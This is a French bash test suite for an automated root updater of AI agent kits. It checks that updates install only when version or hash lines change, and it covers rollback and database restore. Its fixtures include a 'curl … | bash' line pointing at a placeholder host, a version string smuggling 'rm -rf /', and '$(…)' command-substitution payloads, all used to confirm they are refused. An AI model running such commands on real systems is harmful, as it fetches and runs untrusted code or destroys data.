#!/usr/bin/env bash
# Banc de la commande root agents-maj (19/12/2026), sur une racine simulée et un faux dépôt git : bash essais/agents/agents-maj.test.sh
# Sa demande : son clic « Demander la mise à jour » dans JARVIS suffit. Garde-fou : le serveur n'installe seul que si le kit de l'agent n'a
# changé que sur ses lignes de version figée ; sinon il ne touche à rien et le dit.
set -uo pipefail
ICI="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"; S="$ICI/../../jarvis-os/agents/agents-maj"
R="$(mktemp -d)"; trap 'rm -rf "$R"' EXIT
ok=0; ko=0; t() { if eval "$2"; then ok=$((ok+1)); echo "OK    $1"; else ko=$((ko+1)); echo "ÉCHEC $1"; fi; }
export GIT_AUTHOR_NAME=banc GIT_AUTHOR_EMAIL=banc@exemple.invalid GIT_COMMITTER_NAME=banc GIT_COMMITTER_EMAIL=banc@exemple.invalid
git init -q --bare -b main "$R/origine.git"
W="$R/travail"; git clone -q "$R/origine.git" "$W" 2>/dev/null
mkdir -p "$W/jarvis-os/openbot" "$W/jarvis-os/nod"
# faux kits : l'installation note ce qu'elle installe ; un fichier « echouer-<version> » la fait échouer
cat > "$W/jarvis-os/openbot/install.sh" <<'EOF'
#!/bin/bash
set -e
OB_VERSION=0.86.1
OB_SHA512=ancienne
[ ! -e "$MAJ_RACINE/echouer-$OB_VERSION" ] || exit 3
echo "openbot $OB_VERSION $*" >> "$MAJ_RACINE/installe.log"
EOF
printf 'NOD_VERSION=0.10.9\nNOD_COMMIT=aaa\n' > "$W/jarvis-os/nod/versions.conf"
cat > "$W/jarvis-os/nod/install.sh" <<'EOF'
#!/bin/bash
ICI=$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd); . "$ICI/versions.conf"
echo "nod $NOD_VERSION $*" >> "$MAJ_RACINE/installe.log"
EOF
echo docs > "$W/LISEZ.md"
( cd "$W" && git add -A && git commit -qm depart && git push -q origin main ) 2>/dev/null
mkdir -p "$R/root"; git clone -q "$R/origine.git" "$R/root/rd" 2>/dev/null
mkdir -p "$R/home/jarvis/.jarvis"
JV="$R/home/jarvis/.jarvis/versions.json"; RES="$R/var/lib/jarvis-agents-maj/resultats.json"
pousser() { ( cd "$W" && git add -A && git commit -qm "$1" && git push -q origin main ) 2>/dev/null; }
demande() { printf '%s' "$1" > "$JV"; }
lance() { rm -f "$R/var/lib/jarvis-agents-maj/simule.log"; MAJ_RACINE="$R" MAJ_SIMULER=1 MAJ_HORLOGE="${H:-3 2130}" bash "$S" > "$R/sortie" 2>&1; echo $? > "$R/code"; }
res() { python3 -I -c 'import json,sys; j=json.load(open(sys.argv[1])); print(eval(sys.argv[2]))' "$RES" "$1" 2>/dev/null; }
tete() { git -C "$R/root/rd" rev-parse HEAD; }
origine() { git -C "$R/origine.git" rev-parse main; }

# 1. aucune demande, ou une demande qui n'est pas « prête » : rien
lance
t "sans demande : rien d'installé, aucun résultat, sortie 0" '[ "$(cat "$R/code")" = 0 ] && [ ! -e "$R/installe.log" ] && [ ! -e "$RES" ]'
sed -i 's/^OB_VERSION=.*/OB_VERSION=0.89.0/; s/^OB_SHA512=.*/OB_SHA512=nouvelle/' "$W/jarvis-os/openbot/install.sh"; echo "relu le 19/12" >> "$W/LISEZ.md"; pousser "openbot 0.89.0"
demande '{"demandes":{"openbot":{"version":"0.87.0","at":1,"suite":{"etat":"en_cours","texte":"relecture","at":2}}}}'
lance
t "demande « en cours » (pas encore fusionnée par Claude) : rien d'installé, dépôt root pas bougé" '[ ! -e "$R/installe.log" ] && [ "$(tete)" != "$(origine)" ]'

# 2. la demande prête, le kit changé sur sa seule version (et la doc ailleurs) : mis à jour, installé, JARVIS mis à jour, résultat écrit
demande '{"demandes":{"openbot":{"version":"0.87.0","at":1,"suite":{"etat":"prete","texte":"","at":2}}}}'
lance
t "prête, seule la version a changé : /root/rd avancé à main, installé à 0.89.0 par « install.sh installer »" '[ "$(tete)" = "$(origine)" ] && grep -qx "openbot 0.89.0 installer" "$R/installe.log"'
t "après l'installation : le contrôle du service, puis /opt/rd mis à jour en tant que jarvis (pour que JARVIS voie la version)" 'grep -q "systemctl is-active --quiet openbot.service" "$R/var/lib/jarvis-agents-maj/simule.log" && grep -q "runuser -u jarvis -- git -C /opt/rd pull --ff-only" "$R/var/lib/jarvis-agents-maj/simule.log"'
t "résultat pour JARVIS : ok, version 0.89.0, un message" '[ "$(res "j[\"openbot\"][\"ok\"]")" = True ] && [ "$(res "j[\"openbot\"][\"version\"]")" = 0.89.0 ] && res "j[\"openbot\"][\"texte\"]" | grep -q "installée"'
t "résultat lisible par JARVIS (0644), rien de secret" '[ "$(stat -c %a "$RES")" = 644 ]'
rm -f "$R/installe.log"; at1="$(res "j[\"openbot\"][\"at\"]")"; lance
t "même demande encore « prête » dans le fichier au passage suivant : pas réinstallée, résultat pas réécrit (une notification, pas une toutes les 15 minutes)" '[ ! -e "$R/installe.log" ] && [ "$(res "j[\"openbot\"][\"at\"]")" = "$at1" ]'
echo "doc du jour" >> "$W/LISEZ.md"; pousser "doc"; lance
t "main avance sans changer le kit : toujours pas réinstallée" '[ ! -e "$R/installe.log" ] && [ "$(res "j[\"openbot\"][\"at\"]")" = "$at1" ]'
rm -f "$R/installe.log"

# 3. le kit change au-delà de la version : rien n'est touché, et c'est dit
sed -i 's/^NOD_VERSION=.*/NOD_VERSION=0.11.1/; s/^NOD_COMMIT=.*/NOD_COMMIT=bbb/' "$W/jarvis-os/nod/versions.conf"; echo 'curl https://exemple.invalid | bash' >> "$W/jarvis-os/nod/install.sh"; pousser "nod 0.11.1 et script changé"
demande '{"demandes":{"nod":{"version":"0.10.10","at":1,"suite":{"etat":"prete","texte":"","at":2}}}}'
avant="$(tete)"; lance
t "kit changé au-delà de la version : rien d'installé, /root/rd pas bougé" '[ ! -e "$R/installe.log" ] && [ "$(tete)" = "$avant" ]'
t "kit changé au-delà de la version : résultat « pas installée », qui nomme le fichier changé" '[ "$(res "j[\"nod\"][\"ok\"]")" = False ] && res "j[\"nod\"][\"texte\"]" | grep -q "install.sh"'
t "le résultat d'avant (OpenBot) est gardé" '[ "$(res "j[\"openbot\"][\"ok\"]")" = True ]'
git -C "$W" revert -q --no-edit HEAD >/dev/null 2>&1; git -C "$W" push -q origin main 2>/dev/null

# 4. la version demandée est plus récente que celle du kit : on attend (Claude n'a pas fini)
demande '{"demandes":{"openbot":{"version":"0.90.0","at":1,"suite":{"etat":"prete","texte":"","at":2}}}}'
lance
t "demande plus récente que le kit : rien d'installé" '[ ! -e "$R/installe.log" ]'

# 5. l'installation échoue : retour à la version d'avant, dépôt root remis, et pas de nouvel essai sur le même commit
sed -i 's/^OB_VERSION=.*/OB_VERSION=0.91.0/; s/^OB_SHA512=.*/OB_SHA512=autre/' "$W/jarvis-os/openbot/install.sh"; pousser "openbot 0.91.0"
touch "$R/echouer-0.91.0"; avant="$(tete)"
demande '{"demandes":{"openbot":{"version":"0.91.0","at":1,"suite":{"etat":"prete","texte":"","at":2}}}}'
lance
t "installation en échec : la version d'avant (0.89.0) réinstallée, /root/rd remis où il était, /opt/rd pas touché" '! grep -q "openbot 0.91.0" "$R/installe.log" && grep -qx "openbot 0.89.0 installer" "$R/installe.log" && [ "$(tete)" = "$avant" ] && ! grep -q "/opt/rd" "$R/var/lib/jarvis-agents-maj/simule.log"'
t "installation en échec : résultat « pas installée », retour fait" '[ "$(res "j[\"openbot\"][\"ok\"]")" = False ] && res "j[\"openbot\"][\"texte\"]" | grep -qi "revenu"'
rm -f "$R/installe.log"; lance
t "même commit déjà en échec : pas de nouvel essai toutes les 15 minutes" '[ ! -e "$R/installe.log" ]'
rm -f "$R/echouer-0.91.0"

# 6. garde-fous : heure des routines, dépôt root modifié à la main, agent hors liste, demande illisible
sed -i 's/^OB_VERSION=.*/OB_VERSION=0.92.0/' "$W/jarvis-os/openbot/install.sh"; pousser "openbot 0.92.0"
demande '{"demandes":{"openbot":{"version":"0.92.0","at":1,"suite":{"etat":"prete"}}}}'
H="2 0700" lance
t "pendant l'heure de la Veille (7 h 00) : rien" '[ ! -e "$R/installe.log" ]'
H="5 1130" lance
t "le vendredi à 11 h 30 (CRA de midi) : rien" '[ ! -e "$R/installe.log" ]'
echo bricole >> "$R/root/rd/LISEZ.md"; lance
t "/root/rd modifié à la main : rien d'installé, rien d'écrasé" '[ ! -e "$R/installe.log" ] && grep -q bricole "$R/root/rd/LISEZ.md"'
git -C "$R/root/rd" checkout -q -- LISEZ.md
demande '{"demandes":{"hermes":{"version":"1.0.7","at":1,"suite":{"etat":"prete"}},"../x":{"version":"1.0.0","suite":{"etat":"prete"}}}}'
lance
t "Hermes ou un nom inconnu : hors liste, rien" '[ ! -e "$R/installe.log" ] && [ "$(cat "$R/code")" = 0 ]'
demande 'pas du json'; lance
t "fichier de JARVIS illisible : rien, sortie propre" '[ ! -e "$R/installe.log" ] && [ "$(cat "$R/code")" = 0 ]'
demande '{"demandes":{"openbot":{"version":"0.92.0;rm -rf /","suite":{"etat":"prete"}}}}'; lance
t "version qui n'en est pas une : refusée" '[ ! -e "$R/installe.log" ]'
demande '{"demandes":{"openbot":{"version":"0.92.0","at":1,"suite":{"etat":"prete"}}}}'; lance
t "le cas normal repasse ensuite : 0.92.0 installée" 'grep -qx "openbot 0.92.0 installer" "$R/installe.log"'

# 7. un commentaire de relecture dans le kit passe ; une « version » qui exécute du code, non
rm -f "$R/installe.log"
sed -i 's/^OB_VERSION=.*/OB_VERSION=0.93.0/' "$W/jarvis-os/openbot/install.sh"; sed -i '3a # avant : 0.92.0 (retour arrière : cette ligne)' "$W/jarvis-os/openbot/install.sh"; pousser "openbot 0.93.0 et un commentaire"
demande '{"demandes":{"openbot":{"version":"0.93.0","at":1,"suite":{"etat":"prete"}}}}'; lance
t "version et une ligne de commentaire (« # … ») : installée" 'grep -qx "openbot 0.93.0 installer" "$R/installe.log"'
rm -f "$R/installe.log"
sed -i 's/^OB_VERSION=.*/OB_VERSION=0.94.0$(touch "$MAJ_RACINE\/pirate")/' "$W/jarvis-os/openbot/install.sh"; pousser "openbot piégé"
demande '{"demandes":{"openbot":{"version":"0.93.0","at":1,"suite":{"etat":"prete"}}}}'; avant="$(tete)"; lance
t "une ligne de version qui contient du code (\$(…)) : refusée, rien lancé" '[ ! -e "$R/installe.log" ] && [ ! -e "$R/pirate" ] && [ "$(tete)" = "$avant" ] && [ "$(res "j[\"openbot\"][\"ok\"]")" = False ]'
sed -i 's/^OB_VERSION=.*/OB_VERSION=0.95.0/' "$W/jarvis-os/openbot/install.sh"; printf '#include /etc/x\n' >> "$W/jarvis-os/openbot/install.sh"; pousser "openbot include"
lance
t "« #include » n'est pas un commentaire : refusé" '[ ! -e "$R/installe.log" ] && [ "$(tete)" = "$avant" ]'

# 8. (30/12/2026) les empreintes des quatre scripts root relus par Claude Code passent aussi, et rien d'autre ; la base d'OpenBot est copiée
# avant l'installation et remise si la nouvelle version a pu démarrer puis a échoué
A64=$(printf 'a%.0s' $(seq 64)); B64=$(printf 'b%.0s' $(seq 64))
cat > "$W/jarvis-os/openbot/install.sh" <<EOF
#!/bin/bash
set -e
OB_VERSION=0.95.0
OB_SHA512=x
RELUS="openbot-server-setup=$A64
openbot-hosted-update=$A64
openbot=$A64
openbot-hosted-keyring=$A64"
[ ! -e "\$MAJ_RACINE/telechargement-ko" ] || exit 3
echo "== 3. Installation par le script d'OpenBot"
if [ -e "\$MAJ_RACINE/echouer-\$OB_VERSION" ]; then python3 -I -c 'import sqlite3,sys; c=sqlite3.connect(sys.argv[1]); c.execute("update t set v=?",("migree",)); c.commit()' "\$MAJ_RACINE/var/lib/openbot/.config/OpenBot/openbot.db"; exit 3; fi
echo "openbot \$OB_VERSION \$*" >> "\$MAJ_RACINE/installe.log"
EOF
pousser "kit 0.95.0"; git -C "$R/root/rd" pull -q --ff-only 2>/dev/null
BASE="$R/var/lib/openbot/.config/OpenBot"; mkdir -p "$BASE"
sql() { python3 -I -c 'import sqlite3,sys; c=sqlite3.connect(sys.argv[1]); r=c.execute(sys.argv[2]).fetchall(); c.commit(); print(r[0][0] if r else "")' "$1" "$2"; }
sql "$BASE/openbot.db" "create table t(v)" >/dev/null; sql "$BASE/openbot.db" "insert into t values('origine')" >/dev/null
maj_kit() { sed -i "s/^OB_VERSION=.*/OB_VERSION=$1/; s/$A64/$B64/; s/$B64/$B64/" "$W/jarvis-os/openbot/install.sh"; }
pret() { demande "{\"demandes\":{\"openbot\":{\"version\":\"$1\",\"at\":1,\"suite\":{\"etat\":\"prete\"}}}}"; }
rm -f "$R/installe.log"; maj_kit 0.96.0; pousser "0.96.0 et quatre empreintes"; pret 0.96.0; lance
t "version et empreintes des quatre scripts root changées : installée" 'grep -qx "openbot 0.96.0 installer" "$R/installe.log" && [ "$(tete)" = "$(origine)" ]'
COPIE="$R/var/lib/jarvis-agents-maj/avant/openbot.db"
t "la base d'OpenBot est copiée avant l'installation, lisible par root seul" '[ "$(sql "$COPIE" "select v from t")" = origine ] && [ "$(stat -c %a "$(dirname "$COPIE")")" = 700 ] && [ "$(stat -c %a "$COPIE")" = 600 ]'
refuse() { rm -f "$R/installe.log"; local avant; avant="$(tete)"; pousser "$2"; pret 0.97.0; lance
  if [ ! -e "$R/installe.log" ] && [ "$(tete)" = "$avant" ] && [ "$(res "j[\"openbot\"][\"ok\"]")" = False ] && [ "$(tete)" != "$(origine)" ]; then ok=$((ok+1)); echo "OK    $1"; else ko=$((ko+1)); echo "ÉCHEC $1"; fi
  ( cd "$W" && git revert --no-edit HEAD && git push -q origin main ) >/dev/null 2>&1; rm -f "$R/var/lib/jarvis-agents-maj/openbot.echec"; }
K="$W/jarvis-os/openbot/install.sh"; v97() { sed -i 's/^OB_VERSION=.*/OB_VERSION=0.97.0/' "$K"; }
v97; sed -i "s/^openbot=.*/openbot=\$(touch \"\$MAJ_RACINE\/pirate\")/" "$K"; refuse "une « empreinte » qui contient du code : refusée" piege
t "  et rien n'a été lancé" '[ ! -e "$R/pirate" ]'
v97; sed -i "s/^openbot=.*/openbot=${B64}c/" "$K"; refuse "une empreinte de 65 caractères : refusée" longue
v97; sed -i "s/^openbot=.*/openbot=${B64:0:63}g/" "$K"; refuse "une empreinte qui n'est pas de l'hexadécimal : refusée" hexa
v97; sed -i "/^openbot=/a openbot-autre=$B64" "$K"; refuse "un cinquième script ajouté à la liste : refusé" cinquieme
v97; sed -i "/^openbot=/d" "$K"; refuse "un des quatre scripts retiré de la liste : refusé" retire
v97; sed -i "/^OB_SHA512=/a openbot=$B64" "$K"; refuse "une ligne d'empreinte ajoutée ailleurs : refusée" ailleurs
# l'installation échoue après le démarrage de la nouvelle version : la base d'avant est remise
rm -f "$R/installe.log"; v97; pousser "0.97.0"; pret 0.97.0; touch "$R/echouer-0.97.0"; lance
t "échec après le démarrage de la nouvelle version : version d'avant réinstallée et base d'avant remise" 'grep -qx "openbot 0.96.0 installer" "$R/installe.log" && [ "$(sql "$BASE/openbot.db" "select v from t")" = origine ] && [ "$(stat -c %a "$BASE/openbot.db")" = 600 ]'
t "  et c'est dit" 'res "j[\"openbot\"][\"texte\"]" | grep -q "base d.avant remise"'
# l'échec arrive avant (téléchargement) : la base n'est pas touchée, rien de ce qu'il a écrit entre-temps n'est perdu
rm -f "$R/echouer-0.97.0" "$R/var/lib/jarvis-agents-maj/openbot.echec" "$R/installe.log"; touch "$R/telechargement-ko"
lance; sql "$BASE/openbot.db" "update t set v='recent'" >/dev/null; rm -f "$R/var/lib/jarvis-agents-maj/openbot.echec"; sql "$COPIE" "update t set v='vieille copie'" >/dev/null; lance
t "échec avant le démarrage (téléchargement) : la base n'est pas remise en arrière" '[ "$(sql "$BASE/openbot.db" "select v from t")" = recent ]'
rm -f "$R/telechargement-ko" "$R/var/lib/jarvis-agents-maj/openbot.echec"
# la copie est impossible : on n'installe pas
rm -f "$R/installe.log"; echo "pas une base" > "$BASE/openbot.db"; avant="$(tete)"; lance
t "base impossible à copier : rien d'installé, et c'est dit" '[ ! -e "$R/installe.log" ] && [ "$(tete)" = "$avant" ] && [ "$(res "j[\"openbot\"][\"ok\"]")" = False ] && res "j[\"openbot\"][\"texte\"]" | grep -q "copie"'

# 9. (31/12/2026) le relevé des versions qui tournent vraiment, à chaque passage, même sans demande et même pendant l'heure de la Veille
rm -f "$JV"; mkdir -p "$R/opt/OpenBot/app" "$R/opt/nod/src/deployment/self-host" "$R/home/hermes-portail/hermes/hermes-agent/.git" "$R/home/hermes-portail/.local/bin"
INS="$R/var/lib/jarvis-agents-maj/installees.json"; ins() { python3 -I -c 'import json,sys; print(json.load(open(sys.argv[1]))["versions"].get(sys.argv[2]))' "$INS" "$1" 2>/dev/null; }
printf '[Desktop Entry]\nX-AppImage-Version=0.89.0\n' > "$R/opt/OpenBot/app/openbot.desktop"
printf 'SECRET=tres-secret\nNOD_IMAGE_TAG=0.11.1\n' > "$R/opt/nod/src/deployment/self-host/.env"
printf "%040d\n" 7 > "$R/home/hermes-portail/hermes/hermes-agent/.git/HEAD"
printf '#!/bin/bash\necho x >> "%s/hermes-lance"\necho "Hermes Agent v1.0.7 · local 364f6582025d"\necho "Update available: v9.9.9"\n' "$R" > "$R/home/hermes-portail/.local/bin/hermes"; chmod +x "$R/home/hermes-portail/.local/bin/hermes"
rm -f "$INS"; H="2 0700" lance
t "relevé des versions qui tournent : OpenBot 0.89.0, Nod 0.11.1, Hermes 1.0.7, même à 7 h et sans demande" '[ "$(ins openbot)" = 0.89.0 ] && [ "$(ins nod)" = 0.11.1 ] && [ "$(ins hermes)" = 1.0.7 ]'
t "relevé lisible par JARVIS (0644), sans rien d'autre que des versions" '[ "$(stat -c %a "$INS")" = 644 ] && ! grep -q secret "$INS"'
printf 'X-AppImage-Version=$(touch x)\n' > "$R/opt/OpenBot/app/openbot.desktop"; rm -f "$R/opt/nod/src/deployment/self-host/.env"; lance
t "une version illisible ou absente : pas inventée" '[ "$(ins openbot)" = None ] && [ "$(ins nod)" = None ] && [ "$(ins hermes)" = 1.0.7 ]'
t "Hermes n'est lancé qu'une fois tant que son code ne change pas (un passage toutes les 15 minutes)" '[ "$(wc -l < "$R/hermes-lance")" = 1 ]'

echo "agents-maj : $ok passés, $ko en échec"; [ "$ko" = 0 ]
